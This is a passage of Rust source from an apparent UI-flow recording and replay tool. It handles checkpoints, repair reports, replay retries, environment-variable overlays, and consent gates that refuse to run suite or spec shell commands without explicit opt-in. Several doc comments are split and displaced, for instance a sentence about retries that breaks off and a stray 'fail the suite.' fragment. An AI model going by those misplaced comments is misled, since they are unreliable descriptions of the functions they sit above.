            let mut history = stuck.history.clone();
            if let Some(note) = note {
                history.push(Turn::new(TurnKind::Said, note));
            }
            history
        }
        _ => Vec::new(),
    };
    // Repair attempts on this step, each with what the model answered. The
    // first one holds the failure repair started from.
    let attempts: Vec<&flowproof_agent::RepairAttempt> = report
        .map(|report| {
            report
                .attempts
                .iter()
                .filter(|a| a.failing_intent.as_deref() == Some(intent.as_str()))
                .collect()
        })
        .unwrap_or_default();
    let stopped = attempts
        .first()
        .map_or_else(|| err.error.to_string(), |a| a.error_detail.clone());
    history.push(Turn::new(
        TurnKind::Stopped,
        &format!("Stopped at this step: {stopped}"),
    ));
    for attempt in attempts {
        let Some(rationale) = &attempt.rationale else {
            continue;
        };
        let answer = without_full_stop(rationale);
        history.push(Turn::new(
            TurnKind::Tried,
            &if attempt.applied {
                format!("Changed the step and ran the flow again, and it stopped again: {answer}.")
            } else {
                format!("{answer}. Ran the flow again without changing it, and it stopped again.")
            },
        ));
    }
    let from = history.len().saturating_sub(MAX_TURNS);
    Some(Stuck {
        intent,
        history: history.split_off(from),
    })
}

/// What the last recording remembered about the step it stopped at.
fn stuck_step(out: &Path) -> Option<Stuck> {
    let raw = std::fs::read_to_string(checkpoint_path(out)).ok()?;
    serde_json::from_str::<Checkpoint>(&raw).ok()?.stuck
}

/// Leave a failed recording's passed steps for `record --resume`, with what
/// is remembered about the step it stopped at (`stuck`), or clear a stale
/// checkpoint when there is neither. A flow that asserts
/// `assert_no_secret_leak` gets none: its trace is only written once the
/// whole run's leak scan has passed, and a checkpoint written before it
/// would store what that scan exists to refuse. Best-effort - a checkpoint
/// that cannot be written costs a resume, not the failure report.
fn keep_checkpoint(
    out: &Path,
    spec: &FlowSpec,
    err: &flowproof_agent::LocatedRecordError,
    stuck: Option<Stuck>,
) {
    if (err.completed.is_empty() && stuck.is_none()) || !spec.secret_leak_assertions().is_empty() {
        discard_checkpoint(out);
        return;
    }
    let checkpoint = Checkpoint {
        failed_at: err.at.step.as_ref().map(|step| step.number),
        steps: err.completed.clone(),
        stuck,
    };
    let path = checkpoint_path(out);
    let written = serde_json::to_string_pretty(&checkpoint)
        .map_err(|e| e.to_string())
        .and_then(|json| std::fs::write(&path, json).map_err(|e| e.to_string()));
    if let Err(e) = written {
        eprintln!(
            "WARNING: cannot keep a checkpoint at {}: {e}",
            path.display()
        );
    }
}

fn discard_checkpoint(out: &Path) {
    let _ = std::fs::remove_file(checkpoint_path(out));
}

/// The steps `record --resume` replays: a failed recording's checkpoint when
/// there is one (it is always newer than the trace - a finished recording
/// removes it), else the existing trace's. `None` = nothing to resume from.
fn resume_steps(out: &Path) -> Option<(Vec<flowproof_trace::Step>, &'static str)> {
    if let Ok(raw) = std::fs::read_to_string(checkpoint_path(out)) {
        match serde_json::from_str::<Checkpoint>(&raw) {
            Ok(checkpoint) if !checkpoint.steps.is_empty() => {
                return Some((checkpoint.steps, "checkpoint"))
            }
            Ok(_) => {}
            Err(e) => eprintln!("WARNING: ignoring an unreadable checkpoint: {e}"),
        }
    }
    flowproof_replay::load_trace(out)
        .ok()
        .map(|(_, steps)| (steps, "trace"))
        .filter(|(steps, _)| !steps.is_empty())
}

/// Remove the repair report an earlier recording of this flow left. Each
/// recording starts without one and writes its own only if repair runs, so
/// the report never describes a recording older than the latest. Best-effort:
/// a report that cannot be removed is stale, not a reason to stop recording.
fn discard_repair_report(out: &Path) {
    let _ = std::fs::remove_file(repair_report_path(out));
}

fn write_repair_report(out: &Path, report: &flowproof_agent::RepairReport) -> Result<(), String> {
    write_json_report(out, report)
}

fn write_json_report(out: &Path, report: &impl serde::Serialize) -> Result<(), String> {
    let path = repair_report_path(out);
    let json = serde_json::to_string_pretty(report).map_err(|e| e.to_string())?;
    std::fs::write(&path, json).map_err(|e| format!("cannot write {}: {e}", path.display()))
}

fn print_repair_report(report: &flowproof_agent::RepairReport) {
    for attempt in &report.attempts {
        let status = if attempt.applied {
            "patched"
        } else {
            "stopped"
        };
        println!(
            "  [REPAIR {}] {} ({status}): {}",
            attempt.attempt,
            attempt
                .failing_intent
                .as_deref()
                .unwrap_or("<no specific step>"),
            attempt
                .rationale
                .as_deref()
                .unwrap_or(&attempt.error_detail)
        );
    }
    match &report.outcome {
        flowproof_agent::RepairOutcome::Passed => {
            println!(
                "Repair loop: patched and passed after {} attempt(s).",
                report.attempts.len()
            );
        }
        flowproof_agent::RepairOutcome::EngineGap { reason } => {
            eprintln!("Repair loop stopped — looks like an engine gap, not a flow bug: {reason}");
        }
        flowproof_agent::RepairOutcome::BudgetExhausted { last_error } => {
            eprintln!(
                "Repair loop exhausted its attempt budget without a passing run: {last_error}"
            );
        }
        flowproof_agent::RepairOutcome::NotApplicable { reason } => {
            eprintln!("Repair loop did not run: {reason}");
        }
    }
}

/// Replay a just-written trace once, and refuse the recording if it cannot
/// reproduce itself.
///
/// A recording is a claim that the flow can be performed again from the
/// trace alone. Nothing checked that claim: authoring succeeded when the
/// live app happened to cooperate, and a target that was merely reachable
/// at that moment — a button under a rotating carousel, a field beneath a
/// datepicker that had not opened yet — was written down as though it always
/// would be. The first person to learn otherwise was whoever ran the suite.
///
/// The trace is KEPT when the replay fails. It is the evidence for `heal`,
/// and deleting the artifact that explains the failure helps nobody; the
/// exit code and the message carry the verdict instead.
fn verify_recording(
    spec_path: &Path,
    trace_path: &Path,
    values: ValuesArgs,
    json: bool,
    recording: flowproof_driver::RecordingOptions,
) -> Result<u8, String> {
    if !json {
        println!("Verifying the recording by replaying it once...");
    }
    let replayed = cmd_run(
        spec_path,
        RunOptions {
            trace: Some(trace_path.to_path_buf()),
            json,
            retries: 0,
            from: None,
            until: None,
            missing: MissingTrace::Error,
            author: AuthorArg::Rules,
            values,
            recording,
            recovery: suite_checkpoint::RecoveryArgs::default(),
        },
    )?;
    if replayed == EXIT_PASS {
        if !json {
            println!("Verified: the recording reproduces itself.");
        }
        return Ok(EXIT_PASS);
    }
    if !json {
        eprintln!(
            "RECORDING NOT REPRODUCIBLE: the flow was performed, but replaying its own trace \
             failed. The trace at {} is kept as evidence - inspect the run report above, then \
             `flowproof heal` it or re-record. A trace that cannot replay is not a recording.",
            trace_path.display()
        );
    }
    Ok(EXIT_ERROR)
}

/// Every `*.flow.yaml` under `dir`, recursively, in stable (sorted) order.
/// `.flowproof` artifact directories are skipped.
fn discover_specs(dir: &Path, found: &mut Vec<PathBuf>) -> Result<(), String> {
    let entries = std::fs::read_dir(dir).map_err(|e| format!("reading {}: {e}", dir.display()))?;
    let mut entries: Vec<_> = entries.filter_map(Result::ok).map(|e| e.path()).collect();
    entries.sort();
    for path in entries {
        if path.is_dir() {
            if path.file_name().is_some_and(|n| n == ".flowproof") {
                continue;
            }
            discover_specs(&path, found)?;
        } else if path
            .file_name()
            .and_then(|n| n.to_str())
            .is_some_and(|n| n.ends_with(".flow.yaml"))
        {
            found.push(path);
        }
    }
    Ok(())
}

/// Replay a trace, re-running a FAILED attempt up to `retries` extra times
/// with a fresh driver each time. Deterministic replay should be stable,
/// but the infrastructure under it (a dropped CDP frame, a momentarily
/// slow backend) is not — a flow that passes on a second look should not
/// A single-surface recording is made as `header.app.login_user`; replaying
/// it as someone else replays a walkthrough recorded under another user's
/// authorisations. A header with no user (no login at record, or a recording
/// from before 0.14) is not checked.
fn check_replay_login(spec: &FlowSpec, header: &flowproof_trace::Header) -> Result<(), String> {
    match &header.app.login_user {
        Some(recorded) if spec.login.as_ref().map(|l| &l.user) != Some(recorded) => {
            Err("The login changed. Record this flow again.".into())
        }
        _ => Ok(()),
    }
}

fn stage_replay_surface_logins(
    driver: &mut dyn AppDriver,
    spec: &FlowSpec,
    header: &flowproof_trace::Header,
) -> Result<(), String> {
    for (name, recorded) in &header.apps {
        let login = spec.apps.get(name).and_then(|s| s.login.as_ref());
        if recorded.login_user.as_ref() != login.map(|l| &l.user) {
            return Err(format!(
                "The login for surface '{name}' changed. Record this flow again."
            ));
        }
    }
    for (name, surface) in &spec.apps {
        if let Some(login) = &surface.login {
            let recorded = header.apps.get(name).ok_or_else(|| {
                format!("Surface '{name}' is not in the recording. Record this flow again.")
            })?;
            if recorded.name != "sap" {
                return Err(format!(
                    "Surface '{name}' was not recorded as SAP. Record this flow again."
                ));
            }
            driver
                .stage_surface_credentials(name, login.resolved().map_err(|e| e.to_string())?)
                .map_err(|e| e.to_string())?;
        }
    }
    Ok(())
}

/// fail the suite.
///
/// The driver a REPLAY gets: the trace's single app's driver, or — for a
/// `multi` header — a `SurfaceRegistry` rebuilt from the header's own
/// surface map; agent segments additionally use the current spec configuration. Config was
/// stored as WRITTEN; `${VAR}` urls and connections resolve here, fresh,
/// at every replay.
fn replay_driver(
    header: &flowproof_trace::Header,
    spec: &FlowSpec,
) -> Result<Box<dyn AppDriver>, String> {
    if header.app.name != "multi" {
        return driver_for(&header.app.name);
    }
    let targets = replay_surface_targets(header)?;
    let surfaces: std::collections::BTreeMap<_, _> = header
        .apps
        .iter()
        .map(|(n, info)| (n.clone(), (info.name.clone(), info.browser.clone())))
        .collect();
    let segment_spec = spec.clone();
    let factory: flowproof_driver::surface::SurfaceFactory = Box::new(move |name| {
        let (kind, browser) = surfaces.get(name).ok_or_else(|| {
            flowproof_driver::DriverError::Uia(format!("surface '{name}' is not in the header"))
        })?;
        let mut driver: Box<dyn AppDriver> = if kind == "agent" {
            Box::new(agent_surface::AgentSurface::new(
                segment_spec.clone(),
                name.to_string(),
            ))
        } else {
            driver_for(kind).map_err(flowproof_driver::DriverError::Uia)?
        };
        stage_surface_browser(driver.as_mut(), browser.as_ref())?;
        Ok(driver)
    });
    Ok(Box::new(flowproof_driver::surface::SurfaceRegistry::new(
        targets,
        factory,
        std::time::Duration::from_secs(15),
    )))
}

/// Each recorded surface's launch target, from the header alone —
/// `${VAR}` refs resolve NOW, so credentials and hosts come from this
/// run's environment exactly as a single-surface replay resolves its url.
fn replay_surface_targets(
    header: &flowproof_trace::Header,
) -> Result<Vec<(String, flowproof_driver::AppTarget)>, String> {
    header
        .apps
        .iter()
        .map(|(name, info)| {
            let resolve = |v: &Option<String>| -> Result<String, String> {
                match v {
                    Some(raw) => {
                        flowproof_trace::secret::resolve_refs(raw).map_err(|e| e.to_string())
                    }
                    None => Ok(String::new()),
                }
            };
            let target = match info.name.as_str() {
                "web" => {
                    if info.url.is_none() {
                        return Err(format!("web surface '{name}' has no url in the header"));
                    }
                    flowproof_driver::AppTarget {
                        command: resolve(&info.url)?,
                        window_name: String::new(),
                    }
                }
                "sap" => flowproof_driver::AppTarget {
                    command: resolve(&info.url)?,
                    window_name: "SAP".into(),
                },
                // Left RAW, unlike every other arm here: the header stores
                // `command`/`window_title` exactly as written (comment on
                // `AppInfo::command`), and a `${captured.x}` inside can only
                // resolve once the block that captures it has replayed —
                // `SurfaceRegistry::activate` resolves it, and any `${VAR}`
                // alongside it, fresh at the surface's actual activation.
                "agent" | "api" => flowproof_driver::AppTarget {
                    command: String::new(),
                    window_name: String::new(),
                },
                "windows" => flowproof_driver::AppTarget {
                    command: info.command.clone().unwrap_or_default(),
                    window_name: info.window_title.clone().unwrap_or_default(),
                },
                // Pixels mode re-attaches to the window the header recorded.
                "vision" => {
                    if info.window_title.is_none() {
                        return Err(format!(
                            "vision surface '{name}' has no window title in the header"
                        ));
                    }
                    flowproof_driver::AppTarget {
                        command: String::new(),
                        window_name: resolve(&info.window_title)?,
                    }
                }
                id => flowproof_driver::resolve_app(id)
                    .ok_or_else(|| format!("surface '{name}': unknown app '{id}'"))?,
            };
            Ok((name.clone(), target))
        })
        .collect()
}

/// Stage a surface's `browser:` config on its freshly built driver —
/// called by BOTH factories (record from the spec, replay from the
/// header), between the driver's construction and the launch its first
/// activation performs, which is the only window where staging can land.
fn stage_surface_browser(
    driver: &mut dyn AppDriver,
    browser: Option<&flowproof_trace::format::BrowserSetup>,
) -> Result<(), flowproof_driver::DriverError> {
    let Some(browser) = browser.filter(|b| !b.is_empty()) else {
        return Ok(());
    };
    // `downloads_dir` is the one field here resolved from `${VAR}` — see
    // `secret::resolve_downloads_dir`.
    let downloads_dir = flowproof_trace::secret::resolve_downloads_dir(&browser.downloads_dir)
        .map_err(|e| flowproof_driver::DriverError::Uia(e.to_string()))?;
    let mut config = flowproof_driver::WebBrowserConfig::from_setup_parts(
        browser
            .viewport
            .as_ref()
            .map(|v| (v.width, v.height, v.device_scale_factor, v.mobile, v.touch)),
        browser.user_agent.as_deref(),
        &browser.args,
        browser.clock.as_ref().map(|c| flowproof_driver::WebClock {
            at: c.at.clone(),
            timezone: c.timezone.clone(),
        }),
        browser
            .random
            .as_ref()
            .map(|r| flowproof_driver::WebRandom { seed: r.seed }),
        downloads_dir,
    );
    config.reject_consent = browser.consent == Some(flowproof_trace::format::Consent::Reject);
    driver.stage_browser(config)
}

/// The driver a RECORDING run gets: the single app's driver, or — for a
/// multi-surface flow — a `SurfaceRegistry` over `driver_for`, one driver
/// per surface, launched lazily at each surface's first `in:` block.
fn record_driver(spec: &FlowSpec) -> Result<Box<dyn AppDriver>, String> {
    if spec.apps.is_empty() {
        return driver_for(spec.app.id());
    }
    let targets = flowproof_agent::surface_targets(spec).map_err(|e| e.to_string())?;
    let surfaces: std::collections::BTreeMap<_, _> = spec
        .apps
        .iter()
        .map(|(n, s)| (n.clone(), (s.app.id().to_string(), s.browser.clone())))
        .collect();
    let segment_spec = spec.clone();
    let factory: flowproof_driver::surface::SurfaceFactory = Box::new(move |name| {
        let (kind, browser) = surfaces.get(name).ok_or_else(|| {
            flowproof_driver::DriverError::Uia(format!("surface '{name}' is not declared"))
        })?;
        let mut driver: Box<dyn AppDriver> = if kind == "agent" {
            Box::new(agent_surface::AgentSurface::new(
                segment_spec.clone(),
                name.to_string(),
            ))
        } else {
            driver_for(kind).map_err(flowproof_driver::DriverError::Uia)?
        };
        stage_surface_browser(driver.as_mut(), browser.as_ref())?;
        Ok(driver)
    });
    Ok(Box::new(flowproof_driver::surface::SurfaceRegistry::new(
        targets,
        factory,
        std::time::Duration::from_secs(15),
    )))
}

/// fail the suite. Returns the first passing report, else the last
/// failure, with the attempt count.
/// One stderr line per finished step, in the shape of the human verdict
/// lines but live. Only `--json` runs ask for it: their stdout is the
/// report and must stay pure, and without this a long replay is silent
/// until it ends.
fn print_step_progress(step: &flowproof_replay::StepResult) {
    eprintln!("{}", step_progress_line(step));
}

/// A step that only passed on a fallback rung says so live, with the same
/// suffix as the human verdict line.
fn step_progress_line(step: &flowproof_replay::StepResult) -> String {
    let mark = match step.status {
        flowproof_replay::StepStatus::Passed => "PASS",
        flowproof_replay::StepStatus::Failed => "FAIL",
        flowproof_replay::StepStatus::Skipped => "SKIP",
        flowproof_replay::StepStatus::Errored => "ERROR",
    };
    let mut line = format!("  [{mark}] {} {}", step.id, step.intent);
    if step.status != flowproof_replay::StepStatus::Skipped {
        line.push_str(&format!(" ({} ms)", step.duration_ms));
    }
    if step.degraded {
        let tier = step.selector_tier.as_deref().unwrap_or("fallback");
        line.push_str(&format!(" (matched via {tier} fallback)"));
    }
    line
}

/// What a replay says while it runs. `Human` announces retries on stdout;
/// `Json` keeps stdout for the report and streams step progress to stderr;
/// `Quiet` is a suite flow under `--json`, whose verdict lines the suite
/// prints itself.
#[derive(Clone, Copy, PartialEq, Eq)]
enum ReplayOutput {
    Human,
    Json,
    Quiet,
}

#[allow(clippy::too_many_arguments)] // internal plumbing fn; grouping would obscure it
fn replay_with_retries(
    trace_path: &Path,
    header: &flowproof_trace::Header,
    retries: u8,
    output: ReplayOutput,
    secret_scan: &flowproof_replay::SecretScan,
    recording: flowproof_driver::RecordingOptions,
    exports: &std::collections::BTreeMap<String, String>,
    spec: &FlowSpec,
    selection: Option<&flowproof_replay::TraceSelection>,
) -> Result<
    (
        flowproof_replay::RunReport,
        PathBuf,
        u32,
        flowproof_replay::ResolvedExports,
    ),
    String,
> {
    check_replay_login(spec, header)?;
    let mut attempt = 0u32;
    loop {
        attempt += 1;
        let mut driver = replay_driver(header, spec)?;
        // Credentials are SPEC-driven, like the secret-leak scan: the
        // password is not a header field, so it cannot come from the trace,
        // and every `run` has the spec in hand. `${VAR}`s resolve here, on
        // this replay, not at record.
        if let Some(login) = &spec.login {
            driver
                .stage_credentials(login.resolved().map_err(|e| e.to_string())?)
                .map_err(|e| e.to_string())?;
        }
        stage_replay_surface_logins(driver.as_mut(), spec, header)?;
        let (report, run_dir, resolved) = flowproof_replay::run_trace_selected(
            trace_path,
            &mut driver,
            secret_scan,
            recording,
            exports,
            selection,
            |step| {
                if output == ReplayOutput::Json {
                    print_step_progress(step);
                }
            },
        )
        .map_err(|e| e.to_string())?;
        if report.passed || attempt > u32::from(retries) {
            return Ok((report, run_dir, attempt, resolved));
        }
        if output == ReplayOutput::Human {
            println!(
                "  retry {attempt}/{retries}: '{}' failed, re-running",
                report.name
            );
        }
    }
}

/// Export the manifest's `env` to the process (inherited by every flow and
/// hook). Values may carry `${VAR}` references, resolved from the ambient
/// environment — so a suite can re-map or compose existing variables.
///
/// Resolution is LAZY per entry: an unresolvable value is skipped with a
/// warning instead of aborting, so a suite-wide var one flow needs never
/// blocks a flow that doesn't reference it (an `app: api` spec needing
/// only ${DM_API} must run with ${DM_BASE_URL} unset). Flows that DO
/// reference the skipped key still fail at moment-of-use, naming the
/// variable — record and replay both resolve per-use.
fn apply_suite_env(manifest: &flowproof_agent::SuiteManifest) {
    for (key, value) in &manifest.env {
        match flowproof_trace::secret::resolve_refs(value) {
            Ok(resolved) => std::env::set_var(key, resolved),
            Err(e) => eprintln!(
                "warning: suite env `{key}` not set — {e}; \
                 flows that reference ${{{key}}} will fail when they use it"
            ),
        }
    }
}

#[derive(Default)]
struct EnvOverlay {
    previous: Vec<(String, Option<std::ffi::OsString>)>,
}

impl EnvOverlay {
    fn set(&mut self, name: &str, value: &str) {
        if !self.previous.iter().any(|(key, _)| key == name) {
            self.previous
                .push((name.to_string(), std::env::var_os(name)));
        }
        std::env::set_var(name, value);
    }

    /// The names this overlay set, in the order they were first set.
    fn names(&self) -> Vec<String> {
        self.previous.iter().map(|(name, _)| name.clone()).collect()
    }
}

impl Drop for EnvOverlay {
    fn drop(&mut self) {
        for (name, previous) in self.previous.iter().rev() {
            match previous {
                Some(value) => std::env::set_var(name, value),
                None => std::env::remove_var(name),
            }
        }
    }
}

fn valid_env_name(name: &str) -> bool {
    let mut chars = name.chars();
    chars
        .next()
        .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn value_file_scalar(path: &Path, key: &str, value: &serde_yaml::Value) -> Result<String, String> {
    match value {
        serde_yaml::Value::String(s) => Ok(s.clone()),
        serde_yaml::Value::Bool(b) => Ok(b.to_string()),
        serde_yaml::Value::Number(n) => Ok(n.to_string()),
        serde_yaml::Value::Null
        | serde_yaml::Value::Sequence(_)
        | serde_yaml::Value::Mapping(_)
        | serde_yaml::Value::Tagged(_) => Err(format!(
            "values file {} key `{key}` must be a string, number, or bool",
            path.display()
        )),
    }
}

fn apply_values_file(path: &Path, overlay: &mut EnvOverlay) -> Result<(), String> {
    let raw =
        std::fs::read_to_string(path).map_err(|e| format!("reading {}: {e}", path.display()))?;
    let value: serde_yaml::Value =
        serde_yaml::from_str(&raw).map_err(|e| format!("parsing {}: {e}", path.display()))?;
    let Some(mapping) = value.as_mapping() else {
        return Err(format!(
            "values file {} must be a YAML mapping",
            path.display()
        ));
    };
    for (key, value) in mapping {
        let Some(name) = key.as_str() else {
            return Err(format!(
                "values file {} has a non-string key",
                path.display()
            ));
        };
        if !valid_env_name(name) {
            return Err(format!(
                "values file {} key `{name}` is invalid \
                 (must match [A-Za-z_][A-Za-z0-9_]*)",
                path.display()
            ));
        }
        let scalar = value_file_scalar(path, name, value)?;
        overlay.set(name, &scalar);
    }
    Ok(())
}

fn parse_var_arg(raw: &str) -> Result<(&str, &str), String> {
    let Some((name, value)) = raw.split_once('=') else {
        return Err(format!("--var `{raw}` must be KEY=VALUE"));
    };
    if !valid_env_name(name) {
        return Err(format!(
            "--var `{raw}` has invalid key `{name}` \
             (must match [A-Za-z_][A-Za-z0-9_]*)"
        ));
    }
    Ok((name, value))
}

fn apply_values_context(spec_path: &Path, args: &ValuesArgs) -> Result<EnvOverlay, String> {
    let mut overlay = EnvOverlay::default();
    let sibling = default_values_path(spec_path);
    if args.vars_file.is_none() && sibling.exists() {
        apply_values_file(&sibling, &mut overlay)?;
    }
    if let Some(path) = &args.vars_file {
        apply_values_file(path, &mut overlay)?;
    }
    for raw in &args.vars {
        let (name, value) = parse_var_arg(raw)?;
        overlay.set(name, value);
    }
    Ok(overlay)
}

/// Parse a data command's stdout into env pairs. Dotenv-ish and strict:
/// blank lines and `#` comments are skipped; everything else must be
/// `NAME=VALUE` with a `${VAR}`-legal name; the value is taken verbatim
/// (no quote stripping). Anything else is an error naming the line —
/// running flows against half-seeded data is the failure mode to prevent.
fn parse_env_lines(stdout: &str) -> Result<Vec<(String, String)>, String> {
    let mut pairs = Vec::new();
    for (i, line) in stdout.lines().enumerate() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some((name, value)) = line.split_once('=') else {
            return Err(format!("env_from output line {} is not NAME=VALUE", i + 1));
        };
        let name = name.trim();
        if !valid_env_name(name) {
            return Err(format!(
                "env_from output line {} has invalid name '{name}' \
                 (must match [A-Za-z_][A-Za-z0-9_]*)",
                i + 1
            ));
        }
        pairs.push((name.to_string(), value.to_string()));
    }
    Ok(pairs)
}

/// Process-wide consent for running suite-authored shell. A `suite.yaml`'s
/// `env_from`, `before_each` and `after_each` are executed through `sh -c`,
/// so a flow run inside an untrusted directory tree would otherwise run that
/// suite's shell just by being replayed near it (the nearest ancestor
/// `suite.yaml` is discovered automatically). Default deny.
static SUITE_EXEC_ALLOWED: std::sync::atomic::AtomicBool =
    std::sync::atomic::AtomicBool::new(false);

/// Opt this process in to running suite-authored shell. The CLI calls this
/// for `--allow-exec`; trusted embedders (the Python binding, tests) that own
/// the suite they are running call it too. `FLOWPROOF_ALLOW_EXEC=1` is an
/// equal opt-in for non-interactive callers (CI) that cannot answer a prompt.
pub fn allow_suite_exec() {
    SUITE_EXEC_ALLOWED.store(true, std::sync::atomic::Ordering::Relaxed);
}

/// Whether an env-var value opts in: `1` or `true` (any case). Kept pure so
/// the parse is testable on its own. Non-UTF-8 values never opt in.
fn exec_env_opt_in(value: Option<std::ffi::OsString>) -> bool {
    match value.as_deref().and_then(|v| v.to_str()) {
        Some(v) => v == "1" || v.eq_ignore_ascii_case("true"),
        None => false,
    }
}

/// The consent decision, pure so it is testable without global state: either
/// the process opted in, or the environment did.
fn decide_suite_exec(process_opted_in: bool, env_opted_in: bool) -> bool {
    process_opted_in || env_opted_in
}

fn suite_exec_allowed() -> bool {
    decide_suite_exec(
        SUITE_EXEC_ALLOWED.load(std::sync::atomic::Ordering::Relaxed),
        exec_env_opt_in(std::env::var_os("FLOWPROOF_ALLOW_EXEC")),
    )
}

/// The refusal shown when suite-authored shell is blocked. Pure so a test can
/// assert it names the command, its source, and both ways to allow it.
fn suite_exec_refusal(phase: &str, command: &str, source: &str) -> String {
    format!(
        "refusing to run the suite's {phase} command without consent.\n\
         It comes from {source} and would execute this shell:\n    {command}\n\
         flowproof does not run suite-authored shell by default: a flow run \
         inside an untrusted folder would otherwise execute its suite.yaml. \
         If you trust this suite, re-run with --allow-exec (or set \
         FLOWPROOF_ALLOW_EXEC=1)."
    )
}

/// Gate a suite shell surface (`env_from`, `before_each`, `after_each`).
/// `Ok(())` only when the process or environment has consented; otherwise a
/// refusal naming the exact command and the file it came from.
fn guard_suite_exec(phase: &str, command: &str, source: &str) -> Result<(), String> {
    if suite_exec_allowed() {
        Ok(())
    } else {
        Err(suite_exec_refusal(phase, command, source))
    }
}

/// The refusal shown when a spec-authored program is blocked. Pure so a test
/// can assert it names the command and both ways to allow it.
fn spec_exec_refusal(what: &str, command: &str) -> String {
    format!(
        "refusing to run {what} without consent.\n\
         It would execute this program, authored in the flow spec:\n    {command}\n\
         flowproof does not run a spec's agent.command or MCP server command by \
         default: recording a flow from an untrusted source would otherwise run \
         its author's program. If you trust this flow, re-run with --allow-exec \
         (or set FLOWPROOF_ALLOW_EXEC=1)."
    )
}

/// Gate a program authored in the flow spec that `record` spawns as a real
/// process — an `agent.command` or an `mcp.*.command`. A spec is executable
/// code, so recording a flow from an untrusted source would otherwise run its
/// author's program. Same consent as the suite shell (`--allow-exec` /
/// `FLOWPROOF_ALLOW_EXEC`); only `record` reaches this, never replay.
pub(crate) fn guard_spec_exec(what: &str, command: &str) -> Result<(), String> {
    if suite_exec_allowed() {
        Ok(())
    } else {
        Err(spec_exec_refusal(what, command))
    }
}

/// Refuse the arbitrary program a flow's `app: { command, window_title }`
/// (Windows launch driver) would start on record, unless consented — the same
/// gate and `--allow-exec` consent as `agent.command` (audit A2). Covers the
/// top-level `app:` and every surface's `app:`. Record-only; a windows flow's
/// command also launches on replay from the trace header, gated separately
/// (tracked follow-up).
fn guard_launch_exec(spec: &FlowSpec) -> Result<(), String> {
    if let Some((command, _)) = spec.app.launch_parts() {
        guard_spec_exec("the app command", command)?;
    }
    for surface in spec.apps.values() {
        if let Some((command, _)) = surface.app.launch_parts() {
            guard_spec_exec("the app command", command)?;
        }
    }
    Ok(())
}

/// Run the manifest's `env_from` command (if any) and export its stdout as
/// env vars — the bridge from an external data CLI (DataMaker minting test
/// data from SAP) into `${VAR}` references. Runs via `sh -c` from the
/// suite directory, with stdout captured (`.output()` — the one thing
/// `before_each` hooks structurally cannot do). Fails closed on a non-zero
/// exit or malformed output. Runs BEFORE `env:` so declared env can
/// compose/override captured values. Gated by [`guard_suite_exec`].
fn apply_env_from(manifest: &flowproof_agent::SuiteManifest, dir: &Path) -> Result<(), String> {
    let Some(command) = &manifest.env_from else {
        return Ok(());
    };
    guard_suite_exec(
        "env_from",
        command,
        &dir.join("suite.yaml").display().to_string(),
    )?;
    // The data command SEES the suite's `env:`. Minting test data almost
    // always needs the suite's base URL and credentials, and before this
    // the command ran with none of them: a mint script reading $API_BASE
    // got an empty string and failed closed downstream, which cost real
    // diagnosis time in the field.
    //
    // Two orderings are easy to conflate, and only the second changes:
    //   1. which value wins for `${VAR}` at flow time - UNCHANGED, still
    //      process env < env_from output < `env:`;
    //   2. what the env_from CHILD PROCESS sees - now `env:` too.
    // Entries are resolved against the ambient process environment only,
    // and one that does not resolve yet is skipped rather than fatal: it
    // may reference this very command's output, and it gets its turn when
    // `env:` is applied afterwards.
    let mut child = std::process::Command::new("sh");
    child.arg("-c").arg(command).current_dir(dir);
    for (key, value) in &manifest.env {
        if let Ok(resolved) = flowproof_trace::secret::resolve_refs(value) {
            child.env(key, resolved);
        }
    }
    let output = child
        .output()
        .map_err(|e| format!("env_from command failed to start: {e}"))?;
    // The command's stderr is TEED, not swallowed and not merely inherited:
    // echoed so a mint script that explains itself is audible even when it
    // succeeds (half the field diagnosis cost was a script with no voice),
    // AND kept in the error below so a programmatic caller still gets the
    // reason. Inheriting alone would have made the failure message say only
    // "see above", which is useless to `--json`.
    let stderr = String::from_utf8_lossy(&output.stderr);
    if !stderr.trim().is_empty() {
        eprint!("{stderr}");
    }
    if !output.status.success() {
        return Err(format!(
            "env_from command exited with {}: {}",
            output.status.code().unwrap_or(-1),
            stderr.trim()
        ));
    }
    for (name, value) in parse_env_lines(&String::from_utf8_lossy(&output.stdout))? {
        std::env::set_var(name, value);
    }
    Ok(())
}

/// Apply the suite context governing a single spec: discover the nearest
/// `suite.yaml` walking up from the spec (nearest wins), run its
/// `env_from`, export its `env`. `record` and single-spec `run` call this
/// so a flow behaves the same alone as inside its suite — the data a
/// DataMaker CLI mints at suite level reaches `${VAR}` at record time AND
/// replay time. No manifest = no-op. Returns the manifest so callers can
/// apply its non-env defaults (e.g. `browser:`) to the spec.
///
/// Before any of that: seed `${VAR}`s from `flowproof config`'s file,
/// fill-gaps-only, so a bare single-flow run with no suite at all still has
/// something to fall back on (plans/001-credential-config.md, "How it
/// reaches the flow"). This runs unconditionally, ahead of the "no
/// suite.yaml" early return below, precisely because that's the case with
/// nothing else to seed from.
pub fn apply_suite_context(
    spec_path: &Path,
) -> Result<Option<flowproof_agent::SuiteManifest>, String> {
    config::seed_env();
    let Some((manifest, dir)) =
        flowproof_agent::SuiteManifest::discover(spec_path).map_err(|e| e.to_string())?
    else {
        return Ok(None);
    };
    // Name the manifest so a surprising ancestor suite.yaml is visible.
    eprintln!(
        "using suite context from {}",
        dir.join("suite.yaml").display()
    );
    manifest.check_min_version(env!("CARGO_PKG_VERSION"))?;
    apply_env_from(&manifest, &dir)?;
    apply_suite_env(&manifest);
    Ok(Some(manifest))
}

/// Dereference a flow's `session: <name>` ref against its suite's
/// `identities:`, replacing it with the named identity's inline setup - a
/// load-time copy, so the trace stays self-contained. `manifest.is_some()`
/// is the "has a governing suite" signal: a bare name with no suite is a
/// load-time error naming the missing suite. A no-op for an inline `session:`
/// or a flow with no session.
fn dereference_identity(
    spec: &mut FlowSpec,
    manifest: Option<&flowproof_agent::SuiteManifest>,
) -> Result<(), String> {
    let empty = std::collections::BTreeMap::new();
    let identities = manifest.map(|m| &m.identities).unwrap_or(&empty);
    spec.dereference_session(identities, manifest.is_some())
}

/// Reorder discovered specs to honor the manifest's explicit `order`
/// (paths relative to the suite dir); unlisted specs keep their sorted
/// position, after the listed ones.
fn order_specs(specs: &mut [PathBuf], dir: &Path, order: &[String]) {
    if order.is_empty() {
        return;
    }
    let rank = |path: &PathBuf| -> usize {
        let rel = path.strip_prefix(dir).unwrap_or(path);
        order
            .iter()
            .position(|o| Path::new(o) == rel)
            .unwrap_or(order.len())
    };
